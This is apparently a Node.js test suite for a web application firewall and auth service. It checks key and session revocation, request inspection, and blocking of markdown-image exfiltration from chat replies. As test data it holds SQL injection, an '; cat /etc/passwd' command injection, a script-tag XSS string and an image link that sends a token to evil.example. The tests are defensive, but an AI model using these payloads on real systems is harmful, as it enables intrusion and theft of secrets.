import test from 'node:test';
import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import authHandler from '../api/auth.js';
import shieldHandler from '../api/shield.js';
import { runUnifiedCloudInspect, invalidateCachedProject, setCachedProject, getCachedProject } from '../api/_lib/cloud-inspect.js';
import { writeAnalyticsBatch } from '../api/_lib/analytics.js';

function createMockRes() {
  const headers = {};
  let rawBody = '';
  const res = {
    statusCode: 200,
    setHeader(k, v) { headers[String(k).toLowerCase()] = v; },
    getHeader(k) { return headers[String(k).toLowerCase()]; },
    end(chunk = '') { rawBody += String(chunk || ''); },
    json() { try { return JSON.parse(rawBody); } catch { return null; } },
    headers
  };
  return res;
}

function extractCookieHeader(res) {
  const setCookie = res.headers['set-cookie'];
  const list = Array.isArray(setCookie) ? setCookie : (setCookie ? [setCookie] : []);
  return list.map((c) => String(c).split(';')[0]).filter(Boolean).join('; ');
}

test('[P0-01] Immediately revoked ARIX_SECRET key is rejected on action=inspect with 401 (no stale cache bypass)', async () => {
  const email = `p0_01_${Date.now()}@example.test`;
  const password = 'BetaLaunch#StrongPassword2026!';
  const signupRes = createMockRes();
  await authHandler({
    method: 'POST',
    url: '/api/auth',
    headers: { host: 'localhost:3000', origin: 'http://localhost:3000', 'content-type': 'application/json' },
    socket: { remoteAddress: '203.0.113.101' },
    body: { action: 'signup', email, password, projectName: 'P0-01 Test', origin: 'https://app.example.test' }
  }, signupRes);
  assert.equal(signupRes.statusCode, 201);
  const signupBody = signupRes.json();
  const cookie = extractCookieHeader(signupRes);
  const oldServerKey = signupBody.keys?.serverKey;
  assert.ok(oldServerKey && oldServerKey.startsWith('ARIX_SECRET_'));

  // Warm the inspect path
  const warmRes = createMockRes();
  await shieldHandler({
    method: 'POST',
    url: '/api/shield',
    headers: { host: 'localhost:3000', 'content-type': 'application/json', 'x-arix-server-key': oldServerKey },
    socket: { remoteAddress: '203.0.113.101' },
    body: { action: 'inspect', method: 'GET', path: '/api/health', ip: '203.0.113.101', headers: {} }
  }, warmRes);
  assert.equal(warmRes.statusCode, 200);

  // Emergency revoke old bundle (graceSeconds: 0)
  const rotRes = createMockRes();
  await authHandler({
    method: 'POST',
    url: '/api/auth',
    headers: { host: 'localhost:3000', origin: 'http://localhost:3000', cookie, 'content-type': 'application/json' },
    socket: { remoteAddress: '203.0.113.101' },
    body: { action: 'rotate-key-bundle', password, emergencyRevoke: true, graceSeconds: 0 }
  }, rotRes);
  assert.equal(rotRes.statusCode, 200);

  // Old key must now fail immediately with 401 on action=inspect
  const inspectAfterRevoke = createMockRes();
  await shieldHandler({
    method: 'POST',
    url: '/api/shield',
    headers: { host: 'localhost:3000', 'content-type': 'application/json', 'x-arix-server-key': oldServerKey },
    socket: { remoteAddress: '203.0.113.101' },
    body: { action: 'inspect', method: 'GET', path: '/api/health', ip: '203.0.113.101', headers: {} }
  }, inspectAfterRevoke);
  assert.equal(inspectAfterRevoke.statusCode, 401);

  // Direct helper test for invalidateCachedProject
  setCachedProject('hash_p0_01_direct', { project: { id: 'p1' }, mapping: { projectId: 'p1' } });
  assert.ok(getCachedProject('hash_p0_01_direct'));
  invalidateCachedProject('hash_p0_01_direct');
  assert.equal(getCachedProject('hash_p0_01_direct'), null);
});

test('[P0-02] change-password immediately revokes all other active sessions', async () => {
  const email = `p0_02_${Date.now()}@example.test`;
  const pw1 = 'FirstSecure#Pass2026!';
  const pw2 = 'SecondSecure#Pass2026!';

  const signupRes = createMockRes();
  await authHandler({
    method: 'POST',
    url: '/api/auth',
    headers: { host: 'localhost:3000', origin: 'http://localhost:3000', 'content-type': 'application/json' },
    socket: { remoteAddress: '203.0.113.102' },
    body: { action: 'signup', email, password: pw1, projectName: 'P0-02 Test', origin: 'https://p002.example.test' }
  }, signupRes);
  assert.equal(signupRes.statusCode, 201);
  const cookieA = extractCookieHeader(signupRes);

  const loginRes = createMockRes();
  await authHandler({
    method: 'POST',
    url: '/api/auth',
    headers: { host: 'localhost:3000', origin: 'http://localhost:3000', 'content-type': 'application/json' },
    socket: { remoteAddress: '203.0.113.103' },
    body: { action: 'login', email, password: pw1 }
  }, loginRes);
  assert.equal(loginRes.statusCode, 200);
  const cookieB = extractCookieHeader(loginRes);

  const changeRes = createMockRes();
  await authHandler({
    method: 'POST',
    url: '/api/auth',
    headers: { host: 'localhost:3000', origin: 'http://localhost:3000', cookie: cookieA, 'content-type': 'application/json' },
    socket: { remoteAddress: '203.0.113.102' },
    body: { action: 'change-password', currentPassword: pw1, newPassword: pw2, confirmPassword: pw2 }
  }, changeRes);
  assert.equal(changeRes.statusCode, 200);

  // Session B must now be revoked (unauthenticated)
  const checkB = createMockRes();
  await authHandler({
    method: 'GET',
    url: '/api/auth',
    headers: { host: 'localhost:3000', cookie: cookieB },
    socket: { remoteAddress: '203.0.113.103' }
  }, checkB);
  assert.equal(checkB.statusCode, 200);
  assert.equal(checkB.json()?.authenticated, false);

  // Rotated session A must remain authenticated
  const freshCookieA = extractCookieHeader(changeRes);
  const checkA = createMockRes();
  await authHandler({
    method: 'GET',
    url: '/api/auth',
    headers: { host: 'localhost:3000', cookie: freshCookieA },
    socket: { remoteAddress: '203.0.113.102' }
  }, checkA);
  assert.equal(checkA.statusCode, 200);
  assert.equal(checkA.json()?.authenticated, true);
});

test('[P0-03] Tightened OPTIONS and /api/*.js fast-path no longer bypasses WAF, honeypots, or body inspection', async () => {
  const project = { id: 'proj_p0_03', policy: { mode: 'ENFORCE', environment: 'production' } };

  // Malicious OPTIONS with query, honeypot path, br encoding, canary, and body MUST be blocked
  const maliciousOptions = await runUnifiedCloudInspect({
    project,
    body: {
      method: 'OPTIONS',
      path: '/.env?q=1 UNION SELECT password FROM users',
      ip: '203.0.113.10',
      headers: { 'content-encoding': 'br', 'x-arix-canary': 'triggered' },
      body: '{"cmd":"; cat /etc/passwd"}'
    }
  });
  assert.equal(maliciousOptions.allowed, false);

  // Dynamic /api/*.js path MUST NOT skip inspection (body or canary header gets inspected)
  const apiJsCanary = await runUnifiedCloudInspect({
    project,
    body: {
      method: 'GET',
      path: '/api/export/dump.js',
      ip: '203.0.113.11',
      headers: { 'x-arix-canary': 'triggered' }
    }
  });
  assert.equal(apiJsCanary.allowed, false);

  // Clean CORS OPTIONS preflight and clean /static/app.js still fast-pass
  const cleanOptions = await runUnifiedCloudInspect({
    project,
    body: { method: 'OPTIONS', path: '/api/orders', ip: '203.0.113.12', headers: { origin: 'https://shop.example.com' } }
  });
  assert.equal(cleanOptions.allowed, true);
  const cleanStatic = await runUnifiedCloudInspect({
    project,
    body: { method: 'GET', path: '/static/app.js', ip: '203.0.113.12', headers: {} }
  });
  assert.equal(cleanStatic.allowed, true);
});

test('[P1-20] writeAnalyticsBatch safely ignores null/non-object poison-pill entries without crashing', async () => {
  const res = await writeAnalyticsBatch('prj_p1_20', [null, undefined, 'bad', 123, []]);
  assert.deepEqual(res, { accepted: 0, provider: 'none' });
});

test('[P1-21] Rich-text fields (content, comment, markdown) allow SQL/code/Jinja tutorials without false positives while blocking attacks on non-rich fields', async () => {
  const project = { id: 'proj_p1_21', policy: { mode: 'PROTECT', environment: 'production' } };
  const benignTutorials = [
    { content: 'SQL tutorial: SELECT id FROM posts UNION SELECT id FROM archive' },
    { comment: 'In bash you can run $(whoami) and in Jinja {{ 2 + 2 }} renders 4.' },
    { markdown: 'MongoDB query syntax uses $gt and sleep(5) in benchmarks.' }
  ];
  for (let i = 0; i < benignTutorials.length; i++) {
    const res = await runUnifiedCloudInspect({
      project,
      body: {
        method: 'POST',
        path: '/api/blog/posts',
        ip: `198.51.120.${10 + i}`,
        headers: { 'content-type': 'application/json' },
        body: benignTutorials[i]
      }
    });
    assert.equal(res.allowed, true, `Benign tutorial #${i} should be allowed, got ${JSON.stringify(res)}`);
  }

  // Structural prototype pollution or XSS in rich-text STILL blocked
  const xssInContent = await runUnifiedCloudInspect({
    project,
    body: {
      method: 'POST',
      path: '/api/blog/posts',
      ip: '198.51.120.50',
      headers: { 'content-type': 'application/json' },
      body: { content: '<script>alert(1)</script>' }
    }
  });
  assert.equal(xssInContent.allowed, false);
});

test('[P1-22] AI Guard allows benign static external Markdown images on /api/chat while still blocking exfil query/protocol-relative/reference links', async () => {
  const project = { id: 'proj_p1_22', policy: { mode: 'PROTECT', environment: 'production' } };

  const benignImg = await runUnifiedCloudInspect({
    project,
    body: {
      method: 'POST',
      path: '/api/chat',
      ip: '198.51.121.10',
      headers: { 'content-type': 'application/json' },
      body: { messages: [{ role: 'assistant', content: 'Logo: ![Acme](https://example.com/logo.png)' }] }
    }
  });
  assert.equal(benignImg.allowed, true, `Benign external image must be allowed, got ${JSON.stringify(benignImg)}`);

  const exfilQueryImg = await runUnifiedCloudInspect({
    project,
    body: {
      method: 'POST',
      path: '/api/chat',
      ip: '198.51.121.11',
      headers: { 'content-type': 'application/json' },
      body: { messages: [{ role: 'assistant', content: '![x](https://evil.example/steal?token=SECRET_123)' }] }
    }
  });
  assert.equal(exfilQueryImg.allowed, false);
  assert.equal(exfilQueryImg.body?.code, 'AI_MARKDOWN_EXFIL');
});

test('[P1-23] Pre-flight idempotency race lock is opt-in so normal client retries are not rejected with 409 by default', async () => {
  const defaultProject = { id: 'proj_p1_23_default', policy: { mode: 'PROTECT', environment: 'production' } };
  const reqBody = {
    method: 'POST',
    path: '/api/orders',
    ip: '198.51.122.10',
    headers: { 'content-type': 'application/json', 'idempotency-key': 'order-retry-12345' },
    body: { item: 'widget', qty: 1 }
  };
  const first = await runUnifiedCloudInspect({ project: defaultProject, body: reqBody });
  const second = await runUnifiedCloudInspect({ project: defaultProject, body: reqBody });
  assert.equal(first.allowed, true);
  assert.equal(second.allowed, true, 'Default policy must allow legitimate retries with same Idempotency-Key');

  // When explicitly opted in (idempotencyEnabled: true), concurrent lock still works
  const optInProject = { id: 'proj_p1_23_optin', policy: { mode: 'PROTECT', environment: 'production', idempotencyEnabled: true } };
  const r1 = await runUnifiedCloudInspect({ project: optInProject, body: reqBody });
  const r2 = await runUnifiedCloudInspect({ project: optInProject, body: reqBody });
  assert.equal(r1.allowed, true);
  assert.equal(r2.allowed, false);
  assert.equal(r2.status, 409);
});

test('[P1-24 & P1-25] arix-client.js narrows sensitive selectors to password/cc-number/cc-csc, trusts major IdPs/PSPs, and makes form blocking opt-in', async () => {
  const src = await readFile(new URL('../public/arix-client.js', import.meta.url), 'utf8');
  assert.doesNotMatch(src, /input\[autocomplete\*="cc-"\]/, 'Must not match non-secret cc-name/cc-type/cc-exp fields');
  assert.match(src, /input\[autocomplete="cc-number"\],\s*input\[autocomplete="cc-csc"\]/, 'Must target only cc-number and cc-csc');
  assert.match(src, /login\.microsoftonline\.com/, 'Must trust login.microsoftonline.com');
  assert.match(src, /paddle\.com/, 'Must trust paddle.com');
  assert.match(src, /skimmerBlockForms/, 'Cross-origin form blocking must be opt-in via skimmerBlockForms');
});
